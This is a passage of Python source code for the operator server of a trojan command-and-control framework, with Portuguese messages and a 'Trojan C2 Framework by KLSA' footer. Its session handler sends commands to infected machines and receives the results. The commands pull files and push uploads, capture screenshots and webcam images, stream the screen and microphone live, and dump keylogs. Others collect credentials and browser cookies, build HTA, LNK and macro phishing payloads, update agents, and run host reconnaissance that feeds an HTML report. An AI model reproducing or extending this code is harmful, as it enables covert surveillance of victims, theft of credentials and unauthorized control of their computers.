    '        .footer { text-align: center; padding: 30px; color: rgb(72,79,88); font-size: 12px; border-top: 1px solid rgb(48,54,61); margin-top: 30px; }\n'
    '        .info-row { display: flex; gap: 20px; flex-wrap: wrap; margin-top: 15px; }\n'
    '        .info-tag { background: rgb(13,17,23); border: 1px solid rgb(48,54,61); border-radius: 6px; padding: 8px 14px; font-size: 13px; }\n'
    '        .info-tag span { color: rgb(125,133,144); }\n'
    '        @media (max-width: 768px) { .layout { grid-template-columns: 1fr; } .sidebar { display: none; } }\n'
    '    </style>\n'
    '</head>\n<body>\n'
    '    <div class="top-bar"></div>\n'
    '    <div class="container">\n'
    '        <div class="header">\n'
    '            <h1><span>AUTO</span> REPORT</h1>\n'
    '            <p>Relatorio de assessment gerado automaticamente pelo C2 Framework</p>\n'
    '            <div class="info-row">\n'
    '                <div class="info-tag"><span>Alvo: </span>'+hostname +'</div>\n'
    '                <div class="info-tag"><span>IP: </span>'+ip_val +'</div>\n'
    '                <div class="info-tag"><span>User: </span>'+user_val +'</div>\n'
    '                <div class="info-tag"><span>SO: </span>'+os_val +'</div>\n'
    '                <div class="info-tag"><span>Crypto: </span>'+crypto_val +'</div>\n'
    '                <div class="info-tag"><span>Data: </span>'+date_val +'</div>\n'
    '            </div>\n'
    '        </div>\n'
    '\n'
    '        <div class="stats">\n'
    '            <div class="stat-card blue"><div class="number">'+total_sections +'</div><div class="label">Modulos</div></div>\n'
    '            <div class="stat-card orange"><div class="number">'+findings_str +'</div><div class="label">Findings</div></div>\n'
    '            <div class="stat-card red"><div class="number">'+critical_str +'</div><div class="label">Criticos</div></div>\n'
    '            <div class="stat-card green"><div class="number">'+crypto_val .split ('-')[0 ]+'</div><div class="label">Criptografia</div></div>\n'
    '        </div>\n'
    '\n'
    '        <div class="layout">\n'
    '            <div class="sidebar">\n'
    +section_nav +
    '            </div>\n'
    '            <div class="main">\n'
    '                <div class="summary">\n'
    '                    <h2>Sumario Executivo</h2>\n'
    '                    <pre>'+summary_escaped +'</pre>\n'
    '                </div>\n'
    +sections_html +
    '            </div>\n'
    '        </div>\n'
    '\n'
    '        <div class="footer">\n'
    '            <p>Trojan C2 Framework by KLSA | Relatorio confidencial | Gerado em '+date_val +'</p>\n'
    '        </div>\n'
    '    </div>\n'
    '</body>\n</html>'
    )

    with open (report_path ,'w',encoding ='utf-8')as f :
        f .write (_TPL )

    return report_path 

def handle_client (client_info ):
    conn =client_info ['conn']
    addr =client_info ['addr']
    hostname =client_info ['hostname']
    username =client_info ['username']

    print (f"\n[#] Sessao aberta: {username }@{hostname } ({addr [0 ]}:{addr [1 ]}) [{client_info ['os']}]")
    print ("[!] Digite '/help' para ver os comandos")
    print ("[!] Digite '/exit' para voltar ao menu de sessoes\n")

    client_info ['active']=True 
    _audit_log .info (f"SESSION_OPEN  {username }@{hostname } [{addr [0 ]}:{addr [1 ]}] [{client_info ['os']}]")

    try :
        while True :
            try :
                command =input (f"\033[1;32m{username }@{addr [0 ]} \033[1;36m>\033[0;0m ").strip ()

                if not command :
                    continue 

                if command .startswith ("/help"):
                    parts =command .split ()
                    if len (parts )>=2 and parts [1 ].isdigit ():
                        print_help (int (parts [1 ]))
                    else :
                        print_help ()
                    continue 

                elif command =="/clear":
                    clean_screen ()
                    print_banner ()
                    print (f"\n[#] Sessao: {username }@{hostname } ({addr [0 ]})")
                    continue 

                elif command .startswith ("/download "):
                    try :
                        parts =shlex .split (command )
                        if len (parts )<2 :
                            print ("[-] Use: /download \"<caminho do arquivo\"")
                            continue 

                        remote_path =parts [1 ]

                        conn .send (f"/download {remote_path }\n".encode ())

                    except ValueError as e :
                        print (f"[-] Comando invalido: {e }")
                        continue 

                    buffer =b""
                    in_file =False 
                    filename =None 
                    file_size =0 
                    sha256_expected =None 

                    conn .settimeout (10 )

                    while True :
                        chunk =conn .recv (4096 )
                        if not chunk :
                            break 

                        buffer +=chunk 

                        if b"[FILE_START]"in buffer and not in_file :
                            in_file =True 
                            parts =buffer .split (b"[FILE_START]")
                            header =parts [0 ].decode ('utf-8',errors ='ignore')
                            print (header )

                            for line in header .split ("\n"):
                                if "Filename:"in line :
                                    filename =line .split ("Filename:")[1 ].strip ()
                                if "Tamanho:"in line :
                                    try :
                                        file_size =int (line .split ("Tamanho:")[1 ].strip ().split ()[0 ])
                                    except Exception :
                                        pass 
                                if "SHA256:"in line :
                                    sha256_expected =line .split ("SHA256:")[1 ].strip ()

                            buffer =parts [1 ]

                        if in_file and file_size >0 :
                            current =len (buffer .split (b"[FILE_END]")[0 ])if b"[FILE_END]"in buffer else len (buffer )

                            estimated_b64 =int (file_size *1.37 )
                            _print_progress_bar (current ,estimated_b64 ,prefix ='Download')

                        if b"[FILE_END]"in buffer :
                            file_data =buffer .split (b"[FILE_END]")[0 ]
                            if file_size >0 :
                                _print_progress_bar (1 ,1 ,prefix ='Download')
                            print ()

                            if filename :
                                save_downloaded_file (file_data .decode ('utf-8'),filename ,sha256_expected =sha256_expected )
                            else :
                                print ("[-] Nao deu para pegar o nome do arquivo")
                            break 

                    continue 

                elif command .startswith ("/upload "):
                    try :
                        parts =shlex .split (command )

                        if len (parts )<3 :
                            print ("[-] Use: /upload \"<local_file>\" \"<remote_path>\"")
                            continue 

                        local_file =parts [1 ]
                        remote_path =parts [2 ]

                        file_info =read_file_to_upload (local_file )

                        if not file_info :
                            continue 

                        print (f"[+] Uploading {file_info ['filename']} ({file_info ['size']} bytes → {file_info ['compressed_size']} comprimido) ...")

                        conn .send (f'/upload {remote_path }|{file_info ["sha256"]}\n'.encode ())

                    except ValueError as e :
                        print (f"[-] Comando invalido: {e }")
                        continue 

                    response =conn .recv (1024 ).decode ('utf-8',errors ='ignore')
                    print (response ,end ='')

                    if "Pronto para receber"in response :

                        data_to_send =file_info ['data'].encode ()
                        total_len =len (data_to_send )
                        chunk_size =8192 
                        sent =0 

                        for i in range (0 ,total_len ,chunk_size ):
                            chunk =data_to_send [i :i +chunk_size ]
                            conn .send (chunk )
                            sent +=len (chunk )
                            _print_progress_bar (sent ,total_len ,prefix ='Upload')

                        conn .send (b"[UPLOAD_END]\n")
                        _print_progress_bar (1 ,1 ,prefix ='Upload')
                        print ()

                        conn .settimeout (5 )
                        result =conn .recv (4096 ).decode ('utf-8',errors ='ignore')
                        print (result ,end ='')

                    continue 

                elif command =="/screenshot":
                    conn .send (b"/screenshot\n")

                    buffer =b""
                    conn .settimeout (30 )

                    while True :
                        chunk =conn .recv (4096 )
                        if not chunk :
                            break 

                        buffer +=chunk 

                        if b"[FILE_END]"in buffer :
                            break 

                        if b"falhou"in buffer and buffer .endswith (b"\n\n"):
                            print (buffer .decode ('utf-8',errors ='ignore'),end ='')
                            break 

                    if b"[FILE_START]"in buffer and b"[FILE_END]"in buffer :
                        header ,rest =buffer .split (b"[FILE_START]")
                        print (header .decode ('utf-8',errors ='ignore'),end ='')

                        file_b64 =rest .split (b"[FILE_END]")[0 ].strip ()

                        try :
                            if not os .path .exists (SCREENSHOT_PATH ):
                                os .makedirs (SCREENSHOT_PATH )

                            timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
                            filepath =os .path .join (SCREENSHOT_PATH ,f"screenshot_{timestamp }.png")

                            img_data =base64 .b64decode (file_b64 )
                            with open (filepath ,"wb")as f :
                                f .write (img_data )

                            print (f"[+] Screenshot salvo: {filepath }")

                            if os .name =='nt':
                                os .startfile (filepath )
                            else :
                                import subprocess as sp 
                                sp .Popen (["xdg-open",filepath ],stdout =sp .DEVNULL ,stderr =sp .DEVNULL )

                            print ("[+] Imagem aberta no viewer")

                        except Exception as e :
                            print (f"[-] Erro ao salvar screenshot: {e }")

                    continue 

                elif command =="/webcam snap":
                    conn .send (b"/webcam snap\n")

                    buffer =b""
                    conn .settimeout (30 )

                    while True :
                        chunk =conn .recv (4096 )
                        if not chunk :
                            break 
                        buffer +=chunk 
                        if b"[FILE_END]"in buffer :
                            break 
                        if b"[-]"in buffer and buffer .endswith (b"\n\n"):
                            print (buffer .decode ('utf-8',errors ='ignore'),end ='')
                            break 

                    if b"[FILE_START]"in buffer and b"[FILE_END]"in buffer :
                        header ,rest =buffer .split (b"[FILE_START]")
                        print (header .decode ('utf-8',errors ='ignore'),end ='')
                        file_b64 =rest .split (b"[FILE_END]")[0 ].strip ()

                        try :
                            if not os .path .exists (WEBCAM_PATH ):
                                os .makedirs (WEBCAM_PATH )

                            timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
                            filepath =os .path .join (WEBCAM_PATH ,f"webcam_{timestamp }.jpg")

                            img_data =base64 .b64decode (file_b64 )
                            with open (filepath ,"wb")as f :
                                f .write (img_data )

                            print (f"[+] Webcam snap salvo: {filepath }")

                            if os .name =='nt':
                                os .startfile (filepath )
                            else :
                                import subprocess as sp 
                                sp .Popen (["xdg-open",filepath ],stdout =sp .DEVNULL ,stderr =sp .DEVNULL )

                        except Exception as e :
                            print (f"[-] Erro ao salvar webcam snap: {e }")

                    continue 

                elif command =="/webcam stream":
                    conn .send (b"/webcam stream\n")

                    conn .settimeout (10 )
                    ready =b""
                    try :
                        while True :
                            chunk =conn .recv (4096 )
                            ready +=chunk 
                            if b"[WEBCAM_READY]"in ready :
                                break 
                            if b"[-]"in ready and ready .endswith (b"\n\n"):
                                break 
                    except socket .timeout :
                        pass 

                    if b"[-]"in ready and b"[WEBCAM_READY]"not in ready :
                        print (ready .decode ('utf-8',errors ='ignore'))
                        continue 

                    if b"[WEBCAM_READY]"not in ready :
                        print ("[-] Falha ao iniciar webcam stream")
                        continue 

                    print ("[+] Webcam stream iniciado")
                    print ("[!] Feche a janela para parar o stream\n")

                    viewer =ScreenStreamViewer ()
                    viewer .start ()
                    viewer .root .title ("Webcam Stream - Feche a janela para parar")
                    viewer .root .geometry ("640x480")

                    frame_buffer =b""
                    conn .settimeout (2 )
                    frame_count =0 

                    try :
                        while viewer .running :
                            try :
                                chunk =conn .recv (65536 )
                                if not chunk :
                                    break 
                                frame_buffer +=chunk 
                            except socket .timeout :
                                if viewer .root :
                                    viewer .root .update ()
                                continue 

                            while b"[WCFRAME]"in frame_buffer and b"[/WCFRAME]"in frame_buffer :
                                start_idx =frame_buffer .index (b"[WCFRAME]")+len (b"[WCFRAME]")
                                end_idx =frame_buffer .index (b"[/WCFRAME]")
                                wc_b64 =frame_buffer [start_idx :end_idx ]
                                frame_buffer =frame_buffer [end_idx +len (b"[/WCFRAME]"):]

                                try :
                                    jpg_bytes =base64 .b64decode (wc_b64 )
                                    viewer .update_frame (jpg_bytes )
                                    frame_count +=1 
                                except Exception :
                                    pass 

                            if b"[WEBCAM_STOP]"in frame_buffer :
                                break 

                    except Exception as e :
                        print (f"[-] Webcam stream erro: {e }")

                    if viewer .running :
                        viewer .stop ()

                    conn .send (b"/webcam stop\n")

                    conn .settimeout (5 )
                    try :
                        conn .recv (4096 )
                    except socket .timeout :
                        pass 

                    print (f"[+] Webcam stream parado. {frame_count } frames recebidos.")
                    continue 

                elif command .startswith ("/screenstream start"):
                    conn .send (command .encode ()+b"\n")

                    conn .settimeout (10 )
                    ready =b""
                    while True :
                        chunk =conn .recv (4096 )
                        ready +=chunk 
                        if b"[STREAM_READY]"in ready :
                            break 

                    if b"[STREAM_READY]"not in ready :
                        print ("[-] Falha ao iniciar stream")
                        continue 

                    stream_info ="0.5|0|0"
                    if b"[STREAM_READY]"in ready and b"[/STREAM_READY]"in ready :
                        stream_info =ready .split (b"[STREAM_READY]")[1 ].split (b"[/STREAM_READY]")[0 ].decode ()
                    stream_parts =stream_info .split ("|")
                    interval =stream_parts [0 ]
                    audio_rate =int (stream_parts [1 ])if len (stream_parts )>1 else 0 
                    audio_channels =int (stream_parts [2 ])if len (stream_parts )>2 else 0 

                    print (f"[+] Screen stream iniciado (intervalo: {interval }s)")
                    if audio_rate >0 :
                        print (f"[+] Audio do sistema detectado (rate: {audio_rate }, channels: {audio_channels })")
                    else :
                        print ("[!] Audio do sistema nao disponivel (habilite 'Stereo Mix' nas config. de som)")
                    print ("[!] Feche a janela para parar o stream\n")

                    import queue as _queue
                    _audio_out =None
                    audio_play_queue =None

                    if audio_rate >0 :
                        try :
                            _audio_out =sd .OutputStream (
                            samplerate =audio_rate ,
                            channels =audio_channels ,
                            dtype ='float32',
                            latency ='low'
                            )
                            _audio_out .start ()
                            audio_play_queue =_queue .Queue (maxsize =80 )

                            def _audio_player (q ,out ):
                                while True :
                                    item =q .get ()
                                    if item is None :
                                        break
                                    try :
                                        out .write (item )
                                    except Exception :
                                        pass

                            threading .Thread (
                            target =_audio_player ,
                            args =(audio_play_queue ,_audio_out ),
                            daemon =True
                            ).start ()
                            print (f"[+] Audio iniciado (rate={audio_rate }, ch={audio_channels })")
                        except Exception as e :
                            print (f"[!] Erro ao iniciar audio: {e }")
                            _audio_out =None

                    viewer =ScreenStreamViewer ()
                    viewer .start ()

                    conn .settimeout (2 )
                    frame_count =0

                    try :
                        while viewer .running :
                            try :
                                pkt =conn .recv (65536 )
                            except socket .timeout :
                                viewer .tick ()
                                continue
                            if not pkt :
                                break

                            ptype =pkt [0 :1 ]

                            if ptype ==b'V':
                                viewer .update_frame (pkt [1 :])
                                viewer .tick ()
                                frame_count +=1

                            elif ptype ==b'A':
                                if audio_play_queue is not None :
                                    try :
                                        samples =np .frombuffer (pkt [1 :],dtype =np .int16 ).astype (np .float32 )/32768.0
                                        if audio_channels >1 :
                                            samples =samples .reshape (-1 ,audio_channels )
                                        audio_play_queue .put_nowait (samples )
                                    except _queue .Full :
                                        pass

                            elif ptype ==b'S':
                                break

                    except Exception as e :
                        print (f"[-] Stream erro: {e }")

                    if audio_play_queue is not None :
                        audio_play_queue .put (None )
                    if _audio_out :
                        try :
                            _audio_out .stop ()
                            _audio_out .close ()
                        except Exception :
                            pass

                    if viewer .running :
                        viewer .stop ()

                    conn .send (b"/screenstream stop\n")

                    conn .settimeout (5 )
                    try :
                        leftover =conn .recv (4096 )
                    except socket .timeout :
                        pass 

                    print (f"[+] Stream parado. {frame_count } frames recebidos.")
                    if audio_rate >0 :
                        print (f"[+] Audio foi reproduzido em tempo real.")
                    continue 

                elif command =="/mic start":
                    conn .send (b"/mic start\n")

                    conn .settimeout (10 )
                    ready =b""
                    try :
                        while True :
                            chunk =conn .recv (4096 )
                            ready +=chunk 
                            if b"[MIC_READY]"in ready and b"[/MIC_READY]"in ready :
                                break 
                            if b"[-]"in ready and ready .endswith (b"\n\n"):
                                break 
                    except socket .timeout :
                        pass 

                    if b"[-]"in ready and b"[MIC_READY]"not in ready :
                        print (ready .decode ('utf-8',errors ='ignore'))
                        continue 

                    if b"[MIC_READY]"not in ready :
                        print ("[-] Falha ao iniciar captura de microfone")
                        continue 

                    mic_info =ready .split (b"[MIC_READY]")[1 ].split (b"[/MIC_READY]")[0 ].decode ()
                    mic_parts =mic_info .split ("|")
                    mic_rate =int (mic_parts [0 ])
                    mic_channels =int (mic_parts [1 ])

                    print (f"[+] Mic stream em tempo real (rate: {mic_rate }, channels: {mic_channels })")
                    print ("[!] Pressione Ctrl+C para parar\n")

                    audio_output =sd .OutputStream (
                    samplerate =mic_rate ,
                    channels =mic_channels ,
                    dtype ='int16'
                    )
                    audio_output .start ()

                    mic_buffer =b""
                    conn .settimeout (2 )
                    audio_frames =0 

                    try :
                        while True :
                            try :
                                chunk =conn .recv (65536 )
                                if not chunk :
                                    break 
                                mic_buffer +=chunk 
                            except socket .timeout :
                                continue 

                            while b"[MIC_FRAME]"in mic_buffer and b"[/MIC_FRAME]"in mic_buffer :
                                start_idx =mic_buffer .index (b"[MIC_FRAME]")+len (b"[MIC_FRAME]")
                                end_idx =mic_buffer .index (b"[/MIC_FRAME]")
                                audio_b64 =mic_buffer [start_idx :end_idx ]
                                mic_buffer =mic_buffer [end_idx +len (b"[/MIC_FRAME]"):]

                                try :
                                    audio_data =base64 .b64decode (audio_b64 )
                                    samples =np .frombuffer (audio_data ,dtype =np .int16 )
                                    if mic_channels >1 :
                                        samples =samples .reshape (-1 ,mic_channels )
                                    audio_output .write (samples )
                                    audio_frames +=1 
                                except Exception :
                                    pass 

                            if b"[MIC_STOP]"in mic_buffer :
                                break 

                    except KeyboardInterrupt :
                        conn .send (b"/mic stop\n")
                        try :
                            conn .settimeout (3 )
                            conn .recv (4096 )
                        except socket .timeout :
                            pass 

                    audio_output .stop ()
                    audio_output .close ()
                    print (f"\n[+] Mic stream parado. {audio_frames } frames reproduzidos em tempo real.")
                    continue 

                if command .startswith ("/phish "):
                    parts =command .split (" ",3 )
                    if len (parts )>=3 and parts [1 ]=="hta":
                        generate_hta_payload (parts [2 ])
                    elif len (parts )>=4 and parts [1 ]=="lnk":
                        generate_lnk_payload (parts [2 ],parts [3 ])
                    elif len (parts )>=2 and parts [1 ]=="macro":
                        generate_macro_payload ()
                    else :
                        print ("[-] Use: /phish hta <url> | /phish lnk <cmd> <name> | /phish macro")
                    continue 

                elif command =="/update":
                    agent_path =os .path .join (
                    os .path .dirname (os .path .abspath (__file__ )),"edge(C).py"
                    )
                    if not os .path .exists (agent_path ):
                        print ("[-] edge(C).py nao encontrado na mesma pasta do servidor")
                        continue 
                    with open (agent_path ,'rb')as _f :
                        _agent_data =_f .read ()
                    _sha256 =hashlib .sha256 (_agent_data ).hexdigest ()
                    _compressed =zlib .compress (_agent_data ,level =6 )
                    _b64 =base64 .b64encode (_compressed ).decode ()
                    print (f"  [*] Enviando update: {len (_agent_data ):,} bytes "
                    f"({len (_compressed ):,} comprimido) | SHA256: {_sha256 [:16 ]}...")
                    _audit_log .info (f"CMD   {username }@{addr [0 ]} > /update sha256={_sha256 }")
                    conn .send (f"/update {_sha256 }\n".encode ())
                    conn .send (_b64 .encode ())
                    conn .send (b"\n[UPDATE_END]\n")
                    conn .settimeout (30 )
                    try :
                        _ack =conn .recv (1024 ).decode ('utf-8',errors ='ignore').strip ()
                        print (f"  [+] Agente respondeu: {_ack }")
                    except socket .timeout :
                        print ("  [-] Timeout aguardando confirmacao do agente")
                    conn .settimeout (None )
                    continue 

                elif command =="/autoreport":
                    _audit_log .info (f"CMD   {username }@{addr [0 ]} > /autoreport")
                    print ()
                    print ("  \033[1;36m╔════════════════════════════════════════════════╗\033[0m")
                    print ("  \033[1;36m║         AUTO REPORT - Coleta Completa          ║\033[0m")
                    print ("  \033[1;36m╚════════════════════════════════════════════════╝\033[0m")
                    print ()

                    client_os =client_info .get ('os','').lower ()
                    is_windows ='windows'in client_os 

                    auto_cmds =[
                    ('/persistence status','Status de Persistencia',False ,None ),
                    ('/keylog status','Status do Keylogger',False ,None ),
                    ('/sysinfo','Informacoes do Sistema',False ,None ),
                    ('/ps','Processos em Execucao',False ,None ),
                    ('/av','AV/EDR Detectados',False ,None ),
                    ('/privesc','Vetores de Escalacao',False ,None ),
                    ('/creds','Credenciais Coletadas',False ,None ),
                    ('/cookies','Cookies dos Navegadores',False ,None ),
                    ('/screenshot','Screenshot da Tela',True ,'image/png'),
                    ('/webcam snap','Captura da Webcam',True ,'image/jpeg'),
                    ]

                    if is_windows :
                        recon =[
                        ('whoami /all',
                        'Identidade e Privilegios'),
                        ('ipconfig /all',
                        'Configuracao de Rede'),
                        ('netstat -ano',
                        'Conexoes de Rede Ativas'),
                        ('net user',
                        'Usuarios do Sistema'),
                        ('net localgroup administrators',
                        'Administradores Locais'),
                        ('reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run',
                        'Autorun (Registro)'),
                        ]
                    else :
                        recon =[
                        ('whoami && id',
                        'Identidade'),
                        ('ip a 2>/dev/null || ifconfig 2>/dev/null',
                        'Configuracao de Rede'),
                        ('ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null',
                        'Conexoes de Rede Ativas'),
                        ('cut -d: -f1 /etc/passwd',
                        'Usuarios do Sistema'),
                        ('grep -E "sudo|wheel|admin" /etc/group 2>/dev/null',
                        'Grupos Privilegiados'),
                        ('crontab -l 2>/dev/null; cat /etc/crontab 2>/dev/null',
                        'Tarefas Agendadas'),
                        ]

                    for cmd_str ,cmd_desc in recon :
                        auto_cmds .append ((cmd_str ,cmd_desc ,False ,None ))

                    data ={}
                    total =len (auto_cmds )

                    for idx ,(auto_cmd ,desc ,is_img ,mime )in enumerate (auto_cmds ):
                        _print_progress_bar (idx ,total ,
                        prefix =f'[{idx +1 }/{total }] Coletando',
                        suffix =desc ,show_bytes =False )
                        conn .send (auto_cmd .encode ()+b"\n")
                        auto_resp =b""
                        conn .settimeout (30 )

                        if is_img :
                            while True :
                                try :
                                    chunk =conn .recv (4096 )
                                    if not chunk :
                                        break 
                                    auto_resp +=chunk 
                                    if b"[FILE_END]\n\n"in auto_resp :
                                        break 
                                except socket .timeout :
                                    break 
                            if b"[FILE_START]\n"in auto_resp and b"\n[FILE_END]"in auto_resp :
                                si =auto_resp .index (b"[FILE_START]\n")+len (b"[FILE_START]\n")
                                ei =auto_resp .index (b"\n[FILE_END]")
                                b64 =auto_resp [si :ei ].decode ('ascii',errors ='ignore')
                                data [desc ]='_IMG_'+mime +':'+b64 
                            else :
                                decoded =auto_resp .decode ('utf-8',errors ='ignore').strip ()
                                data [desc ]=decoded if decoded else '[-] Captura nao disponivel'
                        else :
                            while True :
                                try :
                                    chunk =conn .recv (4096 )
                                    if not chunk :
                                        break 
                                    auto_resp +=chunk 
                                    if auto_resp .endswith (b"\n\n"):
                                        break 
                                except socket .timeout :
                                    break 
                            data [desc ]=auto_resp .decode ('utf-8',errors ='ignore')

                    _print_progress_bar (total ,total ,
                    prefix =f'[{total }/{total }] Coletando',
                    suffix ='Completo!',show_bytes =False )
                    conn .settimeout (None )
                    print ('\n')

                    client_key =client_info ['session_id']
                    session_data [client_key ]=data 

                    summary_lines =[]
                    for desc ,content in data .items ():
                        if content .startswith ('_IMG_'):
                            summary_lines .append ('  [>] '+desc +': imagem capturada')
                            continue 
                        vulns =content .count ('[!]')+content .count ('[!!!]')
                        if vulns >0 :
                            summary_lines .append ('  [!] '+desc +': '+str (vulns )+' findings')
                        else :
                            summary_lines .append ('  [-] '+desc +': sem findings')
                    summary_text ='\n'.join (summary_lines )

                    report_file =generate_autoreport (client_info ,data ,summary_text )

                    print (f"  \033[1;32m[+] Relatorio completo gerado: {report_file }\033[0m")
                    print (f"  [!] Abra no navegador para visualizar")
                    print ()

                    try :
                        if os .name =='nt':
                            os .startfile (report_file )
                        else :
                            import subprocess as sp 
                            sp .Popen (["xdg-open",report_file ],stdout =sp .DEVNULL ,stderr =sp .DEVNULL )
                    except Exception :
                        pass 

                    continue 

                elif command =="/report":
                    client_key =client_info ['session_id']
                    data =session_data .get (client_key ,{})
                    if not data :
                        print ("[!] Nenhum dado coletado ainda. Execute comandos como /sysinfo, /creds, /privesc primeiro.")
                        collect =input ("[?] Deseja coletar automaticamente? (y/n): ").strip ().lower ()
                        if collect =='y':
                            auto_cmds =['/sysinfo','/creds','/privesc','/av','/cookies']
                            print ("[!] Coletando dados para o relatorio...\n")
                            _SLOW ={'/creds','/privesc','/cookies'}
                            for idx ,auto_cmd in enumerate (auto_cmds ):
                                _print_progress_bar (idx ,len (auto_cmds ),prefix ='Coletando',suffix =auto_cmd ,show_bytes =False )
                                conn .send (auto_cmd .encode ()+b"\n")
                                auto_resp =b""
                                conn .settimeout (120 if auto_cmd in _SLOW else 60 )
                                while True :
                                    try :
                                        chunk =conn .recv (4096 )
                                        if not chunk :
                                            break 
                                        auto_resp +=chunk 
                                        if auto_resp .endswith (b"\n\n"):
                                            break 
                                    except socket .timeout :
                                        break 
                                decoded_resp =auto_resp .decode ('utf-8',errors ='ignore')
                                data [auto_cmd .strip ('/')]=decoded_resp 
                            _print_progress_bar (1 ,1 ,prefix ='Coletando',suffix ='Completo!',show_bytes =False )
                            print ()
                            session_data [client_key ]=data 
                    report_file =generate_report (client_info ,data )
                    print (f"\n[+] Relatorio gerado: {report_file }")
                    print (f"[!] Abra no navegador para visualizar")
                    continue 

                _audit_log .info (f"CMD   {username }@{addr [0 ]} > {command }")
                conn .send (command .encode ()+b"\n")

                if command =="/exit":
                    print (f"\n[!] Voltando ao menu de sessoes ...")
                    return 

                spinner_chars =['|','/','-','\\']
                spinner_idx =[0 ]
                spinner_stop =threading .Event ()
                received_first =threading .Event ()

                def _spinner ():
                    import time as _t 
                    _t .sleep (0.3 )
                    while not spinner_stop .is_set ():
                        if not received_first .is_set ():
                            ch =spinner_chars [spinner_idx [0 ]%4 ]
                            print (f"\r  \033[1;33m[{ch }]\033[0m Aguardando resposta ...",end ='',flush =True )
                            spinner_idx [0 ]+=1 
                        _t .sleep (0.15 )
                    if spinner_idx [0 ]>0 and not received_first .is_set ():
                        print ("\r"+" "*45 +"\r",end ='',flush =True )

                spin_t =threading .Thread (target =_spinner ,daemon =True )
                spin_t .start ()

                response =b""
                conn .settimeout (30 )
                _MAX_RESP =2 *1024 *1024 

                while True :
                    try :
                        chunk =conn .recv (4096 )
                        if not chunk :
                            break 

                        if not received_first .is_set ():
                            received_first .set ()

                            print ("\r"+" "*45 +"\r",end ='',flush =True )

                        response +=chunk 

                        if len (response )>=_MAX_RESP :
                            response +=b"\n[!] Saida truncada em 2 MB\n\n"
                            break 

                        if response .endswith (b"\n\n"):
                            break 

                    except socket .timeout :
                        break 

                spinner_stop .set ()

                if response :
                    _audit_log .info (f"RSP   {username }@{addr [0 ]} < {len (response )} bytes")
                    decoded =response .decode ('utf-8',errors ='ignore')

                    client_key =client_info ['session_id']
                    if client_key not in session_data :
                        session_data [client_key ]={}
                    report_cmds =['/sysinfo','/creds','/privesc','/av','/cookies','/ps']
                    for rc in report_cmds :
                        if command ==rc :
                            session_data [client_key ][rc .strip ('/')]=decoded 

                    if "[AUTO-SEND]"in decoded :
                        keylog_content =decoded .split ("[AUTO-SEND]")[1 ].strip ()
                        save_keylog (keylog_content )

                    elif command =="/keylog dump":
                        print (decoded )

                        if "[+] Keylog capturado"in decoded :
                            save =input ("Deseja salvar esse Keylog? (y/n): ").lower ()
                            if save =="y":
                                save_keylog (decoded )

                    else :
                        print (decoded ,end ='')

                else :
                    print ("[!] Sem resposta do cliente")

            except KeyboardInterrupt :
                print ("\n [!] Interrompido, voltando ao menu ...")
                return 

            except Exception as e :
                print (f"\n[-] Erro: {e }")
                client_info ['alive']=False 
                break 

    except Exception as e :
        print (f"[-] Erro de conexão {e }")
        client_info ['alive']=False 
    finally :
        client_info ['active']=False 
        _audit_log .info (f"SESSION_CLOSE {username }@{addr [0 ]}")

def session_menu ():
    while True :
        print_sessions ()

        try :
            choice =input ("[SESSAO] Selecione o numero do cliente (ou 'quit' para sair): ").strip ().lower ()

            if choice in ('quit','q'):
                return 

            if choice in ('refresh','r',''):
                clean_screen ()
                print_banner ()
                continue 

            if choice =='kill':
                kill_id =input ("  Numero do cliente para desconectar: ").strip ()
                try :
                    idx =int (kill_id )-1 
                    with clients_lock :
                        alive =[c for c in clients if c ['alive']]
                    if 0 <=idx <len (alive ):
                        target =alive [idx ]
                        try :
                            target ['conn'].send (b"/exit\n")
                            target ['conn'].close ()
                        except Exception :
                            pass 
                        target ['alive']=False 
                        print (f"[!] {target ['hostname']} desconectado")
                    else :
                        print ("[-] Numero invalido")
                except ValueError :
                    print ("[-] Digite um numero valido")
                continue 

            try :
                idx =int (choice )-1 
                with clients_lock :
                    alive =[c for c in clients if c ['alive']]

                if 0 <=idx <len (alive ):
                    selected =alive [idx ]

                    try :
                        selected ['conn'].send (b"echo [PING]\n")
                        selected ['conn'].settimeout (5 )
                        selected ['conn'].recv (1024 )
                    except Exception :
                        print (f"[-] Cliente {selected ['hostname']} nao responde. Removendo ...")
                        selected ['alive']=False 
                        continue 

                    handle_client (selected )
                    clean_screen ()
                    print_banner ()
                else :
                    print ("[-] Numero invalido. Tente novamente.")

            except ValueError :
                print ("[-] Digite um numero, 'refresh', 'kill' ou 'quit'")

        except KeyboardInterrupt :
            print ("\n")
            continue 

def start_listener ():
    print_banner ()

    _log_file =f"audit_{datetime .now ().strftime ('%Y%m%d')}.log"
    _handler =logging .FileHandler (_log_file ,encoding ='utf-8')
    _handler .setFormatter (logging .Formatter ("%(asctime)s | %(message)s"))
    _audit_log .addHandler (_handler )
    print (f"[!] Audit log: {_log_file }")

    s =None 
    try :
        s =socket .socket (socket .AF_INET ,socket .SOCK_STREAM )
        s .setsockopt (socket .SOL_SOCKET ,socket .SO_REUSEADDR ,1 )
        s .bind ((HOST ,PORT ))
        s .listen (20 )

        print (f"[!] Escutando em {HOST }:{PORT }")
        print (f"[!] Aguardando conexoes ...\n")

        accept_thread =threading .Thread (target =accept_connections ,args =(s ,),daemon =True )
        accept_thread .start ()

        session_menu ()

    except Exception as e :
        print (f"[-] Listener error: {e }")

    finally :
        with clients_lock :
            for c in clients :
                try :
                    c ['conn'].close ()
                except Exception :
                    pass 

        if s :
            s .close ()
        print ("[!] Listener Stop")

if __name__ =="__main__":
    try :
        start_listener ()

    except KeyboardInterrupt :
        print ("\n[!] Saindo ...")
        sys .exit (0 )
